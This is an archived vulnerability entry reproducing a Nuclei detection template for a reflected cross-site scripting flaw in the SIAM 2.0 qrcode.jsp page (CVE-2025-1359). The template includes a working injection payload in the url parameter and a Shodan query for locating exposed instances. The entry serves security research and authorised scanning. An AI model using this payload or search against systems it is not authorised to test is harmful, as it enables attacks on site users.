---
title: 'siam-xss: SIAM 2.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SIAM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/siam-xss.yaml
biupoc_url: https://poc.biu.life/ti/yHnTfZmMWQjDGXsUQuLPLCVakTxVkrw1f_ILBDAbQFwwgHaMfS1R1dM-bUwaXunKEeBmVOp395WgrmsWCzLxDrQ
references:
- https://s4e.io/tools/siam-cross-site-scripting-xss
- https://vuldb.com/?submit.496171
- https://access.redhat.com/security/cve/cve-2025-1359
- https://cve.imfht.com/detail/CVE-2025-1359?lang=en
- https://app.soos.io/research/vulnerabilities/CVE-2025-1359
- https://vuldb.com/?id.295967
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.6
---

# siam-xss: SIAM 2.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yHnTfZmMWQjDGXsUQuLPLCVakTxVkrw1f_ILBDAbQFwwgHaMfS1R1dM-bUwaXunKEeBmVOp395WgrmsWCzLxDrQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SIAM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Reflected Cross-Site Scripting (XSS) vulnerability has been identified in the SIAM Invitation application. The url parameter of the qrcode.jsp page does not properly sanitize user input, allowing the injection and execution of malicious scripts in the browser.

## PoC

```yaml
id: siam-xss

info:
  name: SIAM 2.0 - Cross-Site Scripting
  author: 3th1c_yuk1
  severity: medium
  description: |
    A Reflected Cross-Site Scripting (XSS) vulnerability has been identified in the SIAM Invitation application. The url parameter of the qrcode.jsp page does not properly sanitize user input, allowing the injection and execution of malicious scripts in the browser.
  reference:
    - https://vuldb.com/?submit.496171
    - https://ftp.ogma.in/blog/understanding-and-mitigating-cve-2025-1359-siam-2-0-vulnerabilities
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"siam-convite"
  tags: siam,convite,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/siam-convite/qrcode.jsp?url=1%22%3E%3Cimg%20src=x%20onerror=alert(document.domain)%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<img src=x onerror=alert(document.domain)>'
          - 'SIAM</a>'
        condition: and

      - type: word
        part: content_type
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 490a0046304402204c0ea4f7d21cf81d2216b7cf99c3f15c7ed582f0985520d8edd95f251019ef8e02205efd210221e7326749bf4e23aa5ef05895c97a71321bcf4a6d6b95dc3ad759d9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_siam-xss-siam-2-0-cross-site-scripting.yaml`](../../pocs/2025/2025_siam-xss-siam-2-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/siam-xss.yaml
- https://s4e.io/tools/siam-cross-site-scripting-xss
- https://vuldb.com/?submit.496171
- https://access.redhat.com/security/cve/cve-2025-1359
- https://cve.imfht.com/detail/CVE-2025-1359?lang=en
- https://app.soos.io/research/vulnerabilities/CVE-2025-1359
- https://vuldb.com/?id.295967
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.6
